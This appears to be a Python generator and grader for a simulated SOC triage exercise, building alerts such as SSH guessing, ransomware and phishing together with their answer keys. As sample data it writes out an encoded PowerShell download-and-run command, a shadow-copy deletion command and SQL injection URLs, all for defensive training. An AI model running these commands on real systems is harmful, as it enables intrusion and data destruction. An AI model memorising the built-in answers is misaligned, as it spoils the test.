"""Builds a SOC shift: ten alerts on ten hosts, each malicious or harmless depending on the seed.

The same rule fires either way. Only the surrounding events, the company handbook and the shift
handover tell them apart, which is what triage is.
"""
import base64
import csv
import datetime as dt
import random
from dataclasses import dataclass, field

QUEUE = 7  # lowest rule level an analyst must look at
SCANNER, MONITOR, CLOUD_EXIT, SANDBOX, SCCM = "10.20.5.10", "10.20.5.20", "198.51.100.50", "sec-sandbox-01", "svc-sccm"
USERS = ["a.mishra", "s.patnaik", "r.das", "p.sahoo", "k.behera", "m.rout", "n.jena", "d.swain", "b.nayak", "t.panda"]
SOURCES = ["dns", "edr", "firewall", "mail", "vpn", "windows"]
EICAR = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


@dataclass
class Case:
    host: str
    verdict: str        # tp: malicious. fp: nothing malicious happened, even if the rule matched
    severity: str
    escalate: str
    rules: list         # rule ids that must fire
    why: str
    events: list = field(default_factory=list)
    handover: list = field(default_factory=list)


def outside(r):
    return f"203.0.113.{r.randint(10, 240)}"


def ssh(host, text):
    return ("auth", host, f"sshd[{4000 + len(text)}]: {text}")


def ssh_guessing(r, kind, user):
    host = f"srv-web-{r.randint(10, 49)}"
    src = SCANNER if kind == "fp" else outside(r)
    ev = [ssh(host, f"Failed password for {user} from {src} port {r.randint(30000, 60000)} ssh2") for _ in range(12)]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["5763"], f"{src} is the company's own vulnerability scanner and no login succeeded.", ev)
    if kind == "minor":
        return Case(host, "tp", "medium", "no", ["5763"], "Real password guessing from the internet, but no login succeeded. Block the address.", ev)
    ev.append(ssh(host, f"Accepted password for {user} from {src} port {r.randint(30000, 60000)} ssh2"))
    return Case(host, "tp", "critical", "yes", ["5763", "40112"], "The guessing ended in a successful login from the same address.", ev)


def powershell(r, kind, user):
    host = f"wks-fin-{r.randint(10, 49)}"
    script = "Get-Service | Out-File C:\\inventory.txt" if kind == "fp" else f"IEX (New-Object Net.WebClient).DownloadString('http://{outside(r)}/a')"
    code = base64.b64encode(script.encode("utf-16-le")).decode()
    base = dict(lab_source="edr", host=host, act="process_start", command=f"powershell.exe -w hidden -enc {code}")
    if kind == "fp":
        ev = [dict(base, account=SCCM, parent="ccmexec.exe")]
        return Case(host, "fp", "low", "no", ["100211"], "Started by the software management agent as svc-sccm; decoded, it only lists services.", ev)
    ev = [dict(base, account=user, parent="WINWORD.EXE"),
          dict(lab_source="edr", host=host, act="network_connection", account=user, process="powershell.exe", dst_ip=script.split("/")[2], dst_port=80)]
    return Case(host, "tp", "critical", "yes", ["100211"], "Word started PowerShell; decoded, it downloads and runs code, and the connection was made.", ev)


def bad_domain(r, kind, user):
    host = SANDBOX if kind == "fp" else f"wks-hr-{r.randint(10, 49)}"
    domain = r.choice(["cdn-update-sync.example", "invoice-share.example"])
    ev = [dict(lab_source="dns", host=host, account="svc-sandbox" if kind == "fp" else user, query=domain) for _ in range(2 if kind == "fp" else 9)]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100221"], "The malware sandbox looks up bad domains on purpose.", ev)
    return Case(host, "tp", "high", "yes", ["100221"], "A normal workstation keeps contacting a known malicious domain: likely infected.", ev)


def travel(r, kind, user):
    host = f"vpn-gw-{r.randint(1, 9)}"
    src = CLOUD_EXIT if kind == "fp" else outside(r)
    country = "Singapore" if kind == "fp" else r.choice(["Romania", "Brazil", "Vietnam"])
    ev = [dict(lab_source="vpn", host=host, act="login", account=user, src_ip="192.0.2.15", country="India")]
    if kind != "fp":
        ev += [dict(lab_source="vpn", host=host, act="mfa_denied", account=user, src_ip=src, country=country) for _ in range(6)]
    ev.append(dict(lab_source="vpn", host=host, act="login", account=user, src_ip=src, country=country,
                   previous_country="India", minutes_since_previous=r.randint(8, 40), risk="impossible_travel"))
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100231"], f"{src} is the company's own cloud VPN exit in Singapore.", ev)
    return Case(host, "tp", "critical", "yes", ["100231", "100233"], "The user denied several MFA prompts, then one was accepted from an unknown foreign address: MFA fatigue.", ev)


def new_admin(r, kind, user):
    host = f"srv-app-{r.randint(10, 49)}"
    new = f"adm-{r.choice(['temp', 'app', 'svc'])}{r.randint(10, 99)}"
    chg = f"CHG{r.randint(4000, 4999)}"
    ev = [dict(lab_source="windows", host=host, event_id="4720", account=user, target_account=new, act="account_created"),
          dict(lab_source="windows", host=host, event_id="4732", account=user, target_account=new, act="added_to_administrators")]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100241"], f"{chg} approves this exact account, host and person.", ev,
                    [f"{chg} (approved): {user} creates local administrator `{new}` on `{host}` for the application upgrade."])
    # A change that nearly matches, to reward checking the details.
    return Case(host, "tp", "high", "yes", ["100241"], f"No change covers it: {chg} is for a different server.", ev,
                [f"{chg} (approved): {user} creates local administrator `adm-upgrade` on `srv-app-{r.randint(50, 80)}`."])


def shadow_copies(r, kind, user):
    host = f"srv-file-{r.randint(10, 49)}"
    chg = f"CHG{r.randint(5000, 5999)}"
    cmd = "vssadmin.exe delete shadows /for=D: /oldest" if kind == "fp" else "vssadmin.exe delete shadows /all /quiet"
    ev = [dict(lab_source="edr", host=host, act="process_start", account="svc-backup" if kind == "fp" else user,
               parent="backupagent.exe" if kind == "fp" else "C:\\Users\\Public\\upd.exe", command=cmd)]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100212"], f"The backup agent removed one old copy under {chg}.", ev,
                    [f"{chg} (approved): backup team frees space on `{host}` by removing the oldest shadow copy, using svc-backup."])
    ev += [dict(lab_source="edr", host=host, act="file_rename", account=user, process="upd.exe", path=f"D:\\Shared\\report{i}.xlsx.locked") for i in range(8)]
    return Case(host, "tp", "critical", "yes", ["100212"], "All copies were deleted by a program in Public, then files were renamed to .locked: ransomware. Isolate now.", ev)


def malware(r, kind, user):
    host = f"wks-it-{r.randint(10, 49)}"
    base = dict(lab_source="edr", host=host, act="malware_detected", account=user)
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100213"], "The hash is the harmless EICAR test file, and the handover announces the test.",
                    [dict(base, threat="EICAR-Test-File", sha256=EICAR, path="C:\\Temp\\eicar.com", outcome="quarantined")],
                    [f"IT is testing the endpoint agent on `{host}` today with the EICAR test file."])
    sha = "%064x" % r.getrandbits(256)
    if kind == "minor":
        return Case(host, "tp", "medium", "no", ["100213"], "Real adware, but it was quarantined before it ran. Record it and confirm the scan is clean.",
                    [dict(base, threat="Adware.Bundler", sha256=sha, path=f"C:\\Users\\{user}\\Downloads\\free-pdf.exe", outcome="quarantined")])
    return Case(host, "tp", "critical", "yes", ["100213"], "A credential-stealing tool was not removed and then read lsass memory.",
                [dict(base, threat="HackTool.CredentialDumper", sha256=sha, path="C:\\Windows\\Temp\\m.exe", outcome="quarantine_failed"),
                 dict(lab_source="edr", host=host, act="process_access", account=user, process="m.exe", target="lsass.exe")])


def injection(r, kind, user):
    host = f"portal-{r.randint(1, 9)}"
    src = outside(r)
    works = kind == "tp"
    ev = [dict(lab_source="waf", host=host, src_ip=src, signature="sql_injection", act="allowed" if works else "blocked",
               url=f"/product?id=1%27%20UNION%20SELECT%20{'NULL,' * i}NULL--", http_status=200 if works else 403,
               bytes=r.randint(400000, 900000) if works and i > 5 else r.randint(300, 900)) for i in range(9)]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100252"], "The penetration test in the handover covers this address and host, and every request was blocked.", ev,
                    [f"Approved penetration test of `{host}` from {src}, 09:00 to 18:00 today."])
    if kind == "minor":
        return Case(host, "tp", "low", "no", ["100252"], "A real attack, but the firewall blocked every request.", ev)
    return Case(host, "tp", "critical", "yes", ["100252"], "Requests were allowed and the last ones returned hundreds of kilobytes: data was probably taken.", ev)


def phishing(r, kind, user):
    host = f"wks-sales-{r.randint(10, 49)}"
    domain = "awareness-training.example" if kind == "fp" else "login-verify-portal.example"
    ev = [dict(lab_source="mail", host=host, act="phishing_delivered", account=user, sender=f"it-support@{domain}",
               subject="Your password expires today", url=f"http://{domain}/reset", spf="pass" if kind == "fp" else "fail")]
    if kind == "minor":
        return Case(host, "tp", "medium", "no", ["100261"], "Real phishing, but nobody opened the link. Remove the mail and block the sender.", ev)
    ev += [dict(lab_source="proxy", host=host, account=user, method=m, url=f"http://{domain}/reset", http_status=200) for m in ("GET", "POST")]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100261"], "This is the company's own phishing exercise, listed in the handover.", ev,
                    [f"HR and IT run a phishing awareness exercise this week. Mails come from `{domain}`."])
    return Case(host, "tp", "high", "yes", ["100261"], "The user opened the link and the POST shows the form was submitted: treat the password as stolen.", ev)


def port_scan(r, kind, user):
    host = f"srv-erp-{r.randint(10, 49)}"
    src = MONITOR if kind == "fp" else outside(r)
    ports = r.sample([21, 22, 23, 25, 80, 110, 135, 139, 443, 445, 1433, 3306, 5432, 8080], 12)
    ev = [dict(lab_source="firewall", host=host, act="deny", src_ip=src, dst_port=p) for p in ports]
    if kind == "fp":
        return Case(host, "fp", "low", "no", ["100272"], f"{src} is the company's monitoring server, which checks services all day.", ev)
    if kind == "minor":
        return Case(host, "tp", "low", "no", ["100272"], "A real scan from the internet, but the firewall denied all of it.", ev)
    ev += [dict(lab_source="firewall", host=host, act="allow", src_ip=src, dst_port=3389),
           dict(lab_source="ids", host=host, act="alert", src_ip=src, signature="Remote Desktop exploit attempt"),
           dict(lab_source="firewall", host=host, act="allow", direction="outbound", dst_ip=src, dst_port=4444)]
    return Case(host, "tp", "critical", "yes", ["100272", "100280"], "The scan found an open port, an exploit followed, and the server then connected back to the attacker.", ev)


KINDS = [(ssh_guessing, True), (powershell, False), (bad_domain, False), (travel, False),
         (new_admin, False), (shadow_copies, False), (malware, True), (injection, True),
         (phishing, True), (port_scan, True)]


def build(number):
    r = random.Random(f"shift {number}")
    harmless = set(r.sample(range(len(KINDS)), r.randint(3, 5)))
    users = r.sample(USERS, len(KINDS))
    cases = []
    for i, (make, has_minor) in enumerate(KINDS):
        kind = "fp" if i in harmless else "minor" if has_minor and r.random() < 0.4 else "tp"
        cases.append(make(r, kind, users[i]))
    r.shuffle(cases)
    return cases


def noise(r):
    host, user = f"wks-ops-{r.randint(10, 99)}", r.choice(USERS)
    return r.choice([
        dict(lab_source="dns", host=host, account=user, query=r.choice(["intranet.example", "mail.example", "news.example"])),
        dict(lab_source="edr", host=host, act="process_start", account=user, parent="explorer.exe", command=r.choice(["EXCEL.EXE", "chrome.exe", "powershell.exe -File C:\\it\\map-drives.ps1"])),
        dict(lab_source="windows", host=host, event_id=r.choice(["4624", "4634"]), account=user, act="logon"),
        dict(lab_source="vpn", host="vpn-gw-0", act="login", account=user, src_ip="192.0.2.20", country="India"),
        ssh(f"srv-db-{r.randint(10, 19)}", f"Accepted publickey for {user} from 10.20.1.{r.randint(2, 250)} port 50222 ssh2"),
    ])


def timeline(number):
    """Interleaves the cases' events with ordinary activity, keeping each case's own order."""
    r = random.Random(f"timeline {number}")
    queues = [list(c.events) for c in build(number)]
    out = []
    while any(queues):
        q = r.choice([q for q in queues if q])
        out.append(q.pop(0))
        if r.random() < 0.6:
            out.append(noise(r))
    # Every log source reports in regularly. One goes quiet half way: the analyst should notice.
    silent = r.choice(SOURCES)
    for i in range(len(out), 0, -8):
        beat = [dict(lab_source=s, host=f"collector-{s}", act="heartbeat") for s in SOURCES if s != silent or i < len(out) / 2]
        out[i:i] = beat
    return out


def handover(number):
    lines = [n for c in build(number) for n in c.handover]
    random.Random(number).shuffle(lines)
    return (f"# Handover, shift {number}\n\nFrom the previous shift. Read `docs/COMPANY.md` as well.\n\n"
            + "\n".join(f"- {n}" for n in lines or ["Nothing to report."]) + "\n")


FIELDS = ["host", "verdict", "severity", "escalate", "technique", "summary"]
LEVELS = ["low", "medium", "high", "critical"]


def grade(number, path):
    with open(path, newline="", encoding="utf-8-sig") as f:
        rows = {(row.get("host") or "").strip().lower(): row for row in csv.DictReader(f)}
    rows.pop("", None)
    cases = build(number)
    right = 0
    for c in cases:
        row = rows.pop(c.host, None)
        if row is None:
            print(f"MISSED  {c.host}: no ticket. Answer: {c.verdict}, {c.severity}, escalate {c.escalate}. {c.why}")
            continue
        got = {k: (row.get(k) or "").strip().lower() for k in FIELDS}
        wrong = []
        if got["verdict"] != c.verdict:
            wrong.append(f"verdict should be {c.verdict}")
        if got["escalate"] != c.escalate:
            wrong.append(f"escalate should be {c.escalate}")
        if got["severity"] not in LEVELS or abs(LEVELS.index(got["severity"]) - LEVELS.index(c.severity)) > 1:
            wrong.append(f"severity should be about {c.severity}")
        if len(got["summary"].split()) < 8:
            wrong.append("the summary is too short for L2 to act on")
        right += not wrong
        print(f"{'WRONG  ' if wrong else 'CORRECT'} {c.host}: {'; '.join(wrong) + '. ' if wrong else ''}{c.why}")
    for host in rows:
        print(f"EXTRA   {host}: not one of this shift's cases")
    print(f"\nShift {number}: {right} of {len(cases)} cases handled correctly.")
    return right


def now():
    return dt.datetime.now(dt.timezone.utc)
